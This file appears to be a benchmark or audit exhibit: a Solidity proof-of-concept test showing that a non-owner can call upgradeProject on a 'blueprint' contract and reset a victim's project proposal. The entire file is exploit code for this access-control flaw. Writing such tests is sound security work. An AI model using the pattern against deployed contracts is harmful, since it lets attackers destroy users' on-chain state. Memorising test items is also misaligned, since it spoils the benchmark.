// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xCAFE);
        _victim(victim);

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(projectId, "base64RecParam", "https://server.example");

        (, bytes32 reqBefore, ) = blueprint.getProjectInfo(projectId);
        assertTrue(reqBefore != bytes32(0), "proposal not set");

        bool ok = _bypass(
            "nonOwnerUpgradeProject",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", projectId)
        );
        assertTrue(ok, "bypass failed");

        (, bytes32 reqAfter, ) = blueprint.getProjectInfo(projectId);
        assertEq(reqAfter, bytes32(0), "requestProposalID not reset");
    }
}
